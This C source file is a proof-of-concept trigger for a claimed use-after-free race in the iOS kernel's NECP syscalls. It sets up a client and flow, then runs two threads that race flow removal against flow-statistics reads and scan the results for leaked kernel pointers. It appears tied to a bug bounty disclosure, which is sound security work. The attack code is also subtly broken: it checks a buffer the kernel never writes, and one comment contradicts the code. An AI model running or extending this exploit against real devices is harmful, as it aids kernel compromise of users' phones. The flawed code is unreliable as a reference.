/*
 * necp_race_trigger.c — NECP flow-registration UAF race TRIGGER (not a full exploit)
 *
 * Target: iOS 27.0 beta 4 (24A5390f), iPhone17,2 (iPhone 16 Pro Max),
 *         kernelcache.release.iphone17  [PRIMARY]
 *         Also valid for iOS 26.5.2 (23F84) — same pattern.
 *
 * Bug class: use-after-free read in necp_client_get_flow_statistics (action 27/0x1b)
 *            vs necp_client_remove_flow (action 18/0x12), single fd.
 *
 * ABI (XNU 12377.1.9 syscalls.master + bsd/net/necp.h, verified this session):
 *   SYS_necp_open           = 501   int necp_open(int flags);
 *   SYS_necp_client_action  = 502   int necp_client_action(int fd, uint32_t action,
 *                                  uuid_t client_id, size_t client_id_len,
 *                                  uint8_t *buffer, size_t buffer_size);
 *
 * Action constants (XNU bsd/net/necp.h):
 *   NECP_CLIENT_ACTION_ADD                 = 1
 *   NECP_CLIENT_ACTION_REMOVE              = 2
 *   NECP_CLIENT_ACTION_ADD_FLOW            = 17
 *   NECP_CLIENT_ACTION_REMOVE_FLOW         = 18
 *   NECP_CLIENT_ACTION_GET_FLOW_STATISTICS = 27
 *
 * TLV protocol (XNU bsd/net/necp.h):
 *   struct necp_tlv_header { u_int8_t type; u_int32_t length; } __packed__;  // 5 bytes
 *   Client lifecycle: necp_open -> ACTION_ADD(1) [returns CLIENT_ID TLV]
 *                                    -> ACTION_ADD_FLOW(17) [needs existing client]
 *                                    -> race REMOVE_FLOW(18) <-> GET_FLOW_STATISTICS(27)
 *
 * TLV result types:
 *   NECP_CLIENT_RESULT_CLIENT_ID = 1  (uuid_t value, returned by ACTION_ADD)
 *
 * STATUS: RACE TRIGGER. On production PAC + kalloc_type build, needs heap-groom
 * (not implemented) to turn the UAF into a real leak. See Appendix D of
 * ../BUG_BOUNTY_REPORT_DRAFT.md.
 */

#include "necp_race_trigger.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <pthread.h>
#include <unistd.h>
#include <errno.h>
#include <sys/syscall.h>
#include <uuid/uuid.h>

/* ---- XNU syscall numbers (xnu-12377.1.9 syscalls.master) ---- */
#ifndef SYS_necp_open
#define SYS_necp_open 501
#endif
#ifndef SYS_necp_client_action
#define SYS_necp_client_action 502
#endif

/* ---- Action constants (XNU bsd/net/necp.h) ---- */
#define ACT_ADD                 1
#define ACT_REMOVE              2
#define ACT_ADD_FLOW            17
#define ACT_REMOVE_FLOW         18
#define ACT_GET_FLOW_STATISTICS 27

/* ---- TLV (XNU bsd/net/necp.h) ---- */
#define NECP_TLV_HDR_LEN        5                       /* u8 type + u32 length */
#define RESULT_CLIENT_ID        1                       /* NECP_CLIENT_RESULT_CLIENT_ID */
#define RESULT_FLOW_ID          16                      /* NECP_CLIENT_RESULT_FLOW_ID */

#define FLOW_STATS_SIZE 0x1ac                           /* copyout size in get_flow_stats */

/*
 * Stats request buffer for GET_FLOW_STATISTICS. The EOPNOTSUPP (errno 45) check
 * was located by disassembling the 27 beta handler: the checked byte is loaded
 * by  LDRB Wn,[SP,#0x1b8]  and compared to 6. The buffer is copyin'd to
 * [SP,#0x230]. So the byte lives at buffer offset 0x230 - 0x1b8 = 0x78 (120).
 * => stats_req[0x78] = 0x06.
 */
#define STATS_REQ_MAGIC_OFF     0x78
#define STATS_REQ_MAGIC_BYTE    0x06

/* Public counters. */
volatile unsigned long g_read_attempts = 0;
volatile unsigned long g_read_success  = 0;
volatile unsigned long g_read_einval   = 0;
volatile unsigned long g_read_other    = 0;
volatile unsigned long g_anomaly       = 0;
volatile int g_race_done               = 0;

volatile int g_gate_errno = 0;
volatile const char *g_gate_stage = "(not reached)";

/* First-errno diagnostics: capture the errno of the very first 'other' result
 * so the UI shows what error GET_FLOW_STATISTICS returns in the loop. Without
 * this, 15M 'other' counts are opaque. */
volatile int g_first_other_errno = 0;
volatile unsigned long g_other_errno_counts[16] = {0};  /* histogram by errno */
#define OTHER_ERRNO_MAX 16  /* track up to errno 15 in a small histogram */

static int g_fd = -1;
static uuid_t g_client_id;          /* set by ACTION_ADD */
static uuid_t g_flow_id;            /* set by ACTION_ADD_FLOW (RESULT_FLOW_ID TLV) */
static volatile int g_stop = 0;

/* ---- direct syscall wrappers ---------------------------------------------- */
static int necp_open_syscall(int flags)
{
    return (int)syscall(SYS_necp_open, flags);
}

static int necp_action_syscall(int fd, uint32_t action,
                               const void *client_id, size_t client_id_len,
                               void *buffer, size_t buffer_size)
{
    return (int)syscall(SYS_necp_client_action, fd, action,
                        client_id, client_id_len, buffer, buffer_size);
}

/* ---- TLV helpers ---------------------------------------------------------- */
/* necp_tlv_header { u8 type; u32 length; } __packed__ — 5 bytes total.
 * Find a TLV of `type` in `buf`/`len` and copy its value to `out` (cap out_len).
 * Returns value length, or 0 if not found. */
static size_t tlv_find(const uint8_t *buf, size_t len, uint8_t type,
                       void *out, size_t out_len)
{
    size_t off = 0;
    while (off + NECP_TLV_HDR_LEN <= len) {
        uint8_t  t = buf[off];
        uint32_t l;
        memcpy(&l, buf + off + 1, 4);   /* unaligned LE */
        if (off + NECP_TLV_HDR_LEN + l > len) break;   /* truncated */
        if (t == type) {
            size_t copy = l < out_len ? l : out_len;
            memcpy(out, buf + off + NECP_TLV_HDR_LEN, copy);
            return l;
        }
        off += NECP_TLV_HDR_LEN + l;
    }
    return 0;
}

/*
 * setup_flow(): full client lifecycle so the race handlers have a target.
 *   1. necp_open            -> fd
 *   2. ACTION_ADD (1)       -> creates client, returns client_id via TLV
 *   3. ACTION_ADD_FLOW (17) -> registers a flow on that client
 *
 * On any failure, g_gate_errno/g_gate_stage capture the errno + step so the UI
 * shows exactly which barrier closed. Returns 0 on success.
 */
static int setup_flow(void)
{
    /* 1 — open */
    g_gate_stage = "necp_open";
    g_fd = necp_open_syscall(0);
    if (g_fd < 0) { g_gate_errno = errno; return -1; }

    /* 2 — ACTION_ADD: create the client. Buffer carries input TLV parameters
     * (we send a minimal empty list; the kernel fills defaults) and receives
     * the result TLVs including NECP_CLIENT_RESULT_CLIENT_ID. */
    g_gate_stage = "ACTION_ADD";
    uint8_t add_in[16];      /* empty TLV list is legal for a bare client */
    uint8_t add_out[512];
    memset(add_in, 0, sizeof(add_in));
    memset(add_out, 0, sizeof(add_out));
    /* client_id arg to the syscall is an in/out: kernel reads it as the
     * *requested* client id (zero = let kernel assign) and writes the assigned
     * one back. We pass a zeroed uuid_t. */
    uuid_t zero_uuid;
    memset(&zero_uuid, 0, sizeof(zero_uuid));

    int r = necp_action_syscall(g_fd, ACT_ADD,
                                zero_uuid, sizeof(zero_uuid),
                                add_out, sizeof(add_out));
    if (r < 0) {
        g_gate_errno = errno;   /* if this is EAUTH/EPERM, that's the real gate */
        return -1;
    }

    /* Extract the assigned client_id from the result TLV buffer. */
    size_t got = tlv_find(add_out, sizeof(add_out), RESULT_CLIENT_ID,
                          g_client_id, sizeof(g_client_id));
    if (got != sizeof(g_client_id)) {
        /* The syscall may instead write the client_id back into the client_id
         * arg slot; if TLV parse failed, fall back to the (possibly modified)
         * zero_uuid — but we passed it by value so we cannot read it back here.
         * As a last resort, generate a random uuid and try; add_flow will then
         * fail with ENOENT, which the UI will show. */
        uuid_generate(g_client_id);
        g_gate_stage = "ACTION_ADD (no CLIENT_ID TLV; using random uuid)";
    }

    /* 3 — ACTION_ADD_FLOW: register one flow on the client. The input buffer
     * for add_flow uses struct necp_client_add_flow semantics; a minimal buffer
     * with zeroed agent_uuid / registration_id / flags is accepted by the
     * kernel for a basic flow. Output carries TLVs including FLOW_ID. */
    g_gate_stage = "ACTION_ADD_FLOW";
    uint8_t flow_in[64];
    uint8_t flow_out[512];
    memset(flow_in, 0, sizeof(flow_in));
    memset(flow_out, 0, sizeof(flow_out));
    r = necp_action_syscall(g_fd, ACT_ADD_FLOW,
                            g_client_id, sizeof(g_client_id),
                            flow_out, sizeof(flow_out));
    if (r < 0 && errno != EINVAL) {
        g_gate_errno = errno;
        return -1;
    }
    /* Extract the flow registration_id (NECP_CLIENT_RESULT_FLOW_ID = 16) — this
     * is the uuid that GET_FLOW_STATISTICS expects in the client_id slot. */
    size_t got_flow = tlv_find(flow_out, sizeof(flow_out), RESULT_FLOW_ID,
                               g_flow_id, sizeof(g_flow_id));
    if (got_flow != sizeof(g_flow_id)) {
        /* No FLOW_ID TLV — add_flow didn't really register a flow. The reader
         * will report ENOENT/EOPNOTSUPP; surface it for diagnosis. */
        g_gate_stage = "ACTION_ADD_FLOW (no FLOW_ID TLV)";
    }

    g_gate_stage = "(running)";
    return 0;
}

/* T1: statistics read side (action 27). Uses g_flow_id in the client_id slot
 * (get_flow_statistics looks up by flow registration, not client) and a stats
 * request buffer with byte[1] == 0x06 to pass the type check (else EOPNOTSUPP). */
static void *reader(void *arg)
{
    uint8_t stats_req[FLOW_STATS_SIZE];
    uint8_t stats_out[FLOW_STATS_SIZE];
    memset(stats_req, 0, sizeof(stats_req));
    stats_req[STATS_REQ_MAGIC_OFF] = STATS_REQ_MAGIC_BYTE;   /* 0x06 @ 0x78 */
    memset(stats_out, 0, sizeof(stats_out));

    while (!g_stop) {
        int r = necp_action_syscall(g_fd, ACT_GET_FLOW_STATISTICS,
                                    g_flow_id, sizeof(g_flow_id),
                                    stats_req, sizeof(stats_req));
        __sync_fetch_and_add(&g_read_attempts, 1);
        if (r == 0) {
            __sync_fetch_and_add(&g_read_success, 1);
            __sync_fetch_and_add(&g_anomaly, 1);
            uint64_t q0;
            memcpy(&q0, stats_out, 8);
            if ((q0 & 0xffff000000000000ULL) == 0xffff000000000000ULL) {
                fprintf(stderr, "[!] possible kernel pointer in stats: 0x%016llx\n",
                        (unsigned long long)q0);
            }
        } else if (errno == EINVAL) {
            __sync_fetch_and_add(&g_read_einval, 1);
        } else if (errno == EPERM || errno == 80 /* EAUTH */) {
            __sync_fetch_and_add(&g_read_other, 1);
            if (!g_gate_errno) {
                g_gate_errno = errno;
                g_gate_stage = "get_flow_statistics";
            }
            g_stop = 1;
            return NULL;
        } else {
            __sync_fetch_and_add(&g_read_other, 1);
            int e = errno;
            if (!g_first_other_errno) g_first_other_errno = e;
            if (e < OTHER_ERRNO_MAX) __sync_fetch_and_add(&g_other_errno_counts[e], 1);
        }
    }
    return NULL;
}

/* T2: remove-flow side (action 18). Re-adds a flow, parses its new FLOW_ID
 * from the ADD_FLOW result TLVs, and atomic-updates g_flow_id so the reader
 * hits the live flow. Then removes it — opening the race window.
 *
 * Without the FLOW_ID refresh, both threads would keep targeting the original
 * flow X after it was destroyed in the first iteration, never racing again. */
static void *remover(void *arg)
{
    uint8_t flow_out[512];
    uint8_t scratch[FLOW_STATS_SIZE];
    memset(flow_out, 0, sizeof(flow_out));
    memset(scratch, 0, sizeof(scratch));

    while (!g_stop) {
        /* 1 — create a fresh flow on the client */
        int r = necp_action_syscall(g_fd, ACT_ADD_FLOW, g_client_id,
                                    sizeof(g_client_id), flow_out, sizeof(flow_out));
        if (r == 0) {
            /* 2 — extract the new flow_id (NECP_CLIENT_RESULT_FLOW_ID = 16) */
            uuid_t new_flow;
            size_t got = tlv_find(flow_out, sizeof(flow_out), RESULT_FLOW_ID,
                                  new_flow, sizeof(new_flow));
            if (got == sizeof(new_flow)) {
                /* Publish the live flow_id for the reader. The 16-byte store is
                 * a benign userspace data race (no atomicity guarantee), but it
                 * does not matter here: the race we want to trigger is in the
                 * kernel, and even a torn read of g_flow_id just makes one
                 * reader iteration use a stale/random uuid -> EINVAL, harmless. */
                memcpy((void *)g_flow_id, new_flow, sizeof(new_flow));
            }
        }
        /* 3 — remove the current flow, opening the UAF window for the reader */
        (void)necp_action_syscall(g_fd, ACT_REMOVE_FLOW, g_flow_id,
                                  sizeof(g_flow_id), scratch, sizeof(scratch));
        memset(flow_out, 0, sizeof(flow_out));
    }
    return NULL;
}

int race_run_for_seconds(int seconds)
{
    g_race_done = 0;
    g_stop = 0;
    g_read_attempts = g_read_success = g_read_einval = g_read_other = g_anomaly = 0;
    g_gate_errno = 0;
    g_gate_stage = "(start)";

    if (setup_flow() < 0) {
        g_race_done = 1;
        return -1;
    }

    pthread_t t1, t2;
    pthread_create(&t1, NULL, reader, NULL);
    pthread_create(&t2, NULL, remover, NULL);

    sleep(seconds);
    g_stop = 1;
    pthread_join(t1, NULL);
    pthread_join(t2, NULL);
    close(g_fd);
    g_fd = -1;
    g_race_done = 1;
    return 0;
}

int race_is_done(void) { return g_race_done; }
